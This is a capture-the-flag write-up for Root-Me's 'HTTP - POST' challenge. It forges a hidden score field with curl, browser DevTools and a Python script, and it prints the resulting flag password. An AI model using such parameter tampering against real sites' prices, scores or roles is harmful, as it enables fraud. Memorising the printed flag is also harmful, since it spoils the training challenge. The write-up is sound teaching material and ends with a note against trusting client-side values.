---
title: "[Root-Me] Web - HTTP - POST"
date: 2026-12-21 13:30:00 +0100
categories: [Web, Root-Me]
tags: [root-me, web, web-server, http, post, parameter-tampering, curl, devtools]
image:
  path: /assets/post/root-me/icon.svg
  alt: Root-Me Logo
---

A write-up for the **HTTP - POST** challenge from [Root-Me](https://www.root-me.org/en/Challenges/Web-Server/HTTP-POST) (Web - Server category).

## HTTP - POST

**Goal**  
The challenge (`http://challenge01.root-me.org/web-serveur/ch56/`) asks us to *"Find a way to beat the top score!"* (999,999). Clicking the **Give a try!** button generates a random score in the browser and submits it in an HTTP `POST` form. Our goal is to submit a score strictly greater than `999999` and retrieve the flag.

**Tools used**
- Browser DevTools (Inspector / Network)
- `curl` *(alternative)*

**Solution**

1. **Inspect the HTML form**

   Viewing the source shows that the score is computed **client-side** inside an inline `onsubmit` JavaScript handler and placed into a hidden form field `score`:

   ```html
   <form action="" method="POST"
     onsubmit="document.getElementsByName('score')[0].value = Math.floor(Math.random() * 1000001)">
     <input type="hidden" name="score" value="" />
     <input type="submit" name="generate" value="Give a try!" />
   </form>
   ```

   Because the server blindly trusts the `score` parameter received in the `POST` body, we don't need to rely on `Math.random()` at all!

2. **Send a custom `POST` request with `curl`**

   Submit `score=1000000` (or any number `> 999999`) directly via `curl`:

   ```text
   $ curl -s -X POST "http://challenge01.root-me.org/web-serveur/ch56/" \
     -d "score=1000000&generate=Give+a+try%21"
   ...
   You win! Here is your password: H7tp_h4s_N0_s3Cr37S_F0r_y0U
   ```

## Alternative Solutions

- **Edit the DOM in Browser DevTools**: Open Inspector (`F12`), find the `<form>` tag, change `Math.floor(Math.random() * 1000001)` to `10000000` (or remove the `onsubmit` handler and set `value="1000000"` on the hidden `score` input), then click **Give a try!**.
- **Firefox / Chrome DevTools "Edit and Resend"**: Click the button once normally, open the **Network** tab, right-click the `POST` request, choose **Edit and Resend** (or copy as `fetch`/`curl`), change `score=...` to `score=1000000`, and send it again.
- **Python (`urllib.request`)**:
  ```python
  import urllib.parse, urllib.request

  data = urllib.parse.urlencode({"score": 1000000, "generate": "Give a try!"}).encode()
  resp = urllib.request.urlopen("http://challenge01.root-me.org/web-serveur/ch56/", data=data)
  print(resp.read().decode())
  ```

## Security Notes

- Never trust client-submitted game scores, prices, roles, or hidden form fields. Any HTTP `POST` parameter can be forged trivially with `curl` or DevTools — sensitive state and calculations must always happen on the server.

## Flag

> `H7tp_h4s_N0_s3Cr37S_F0r_y0U`
{: .prompt-tip }
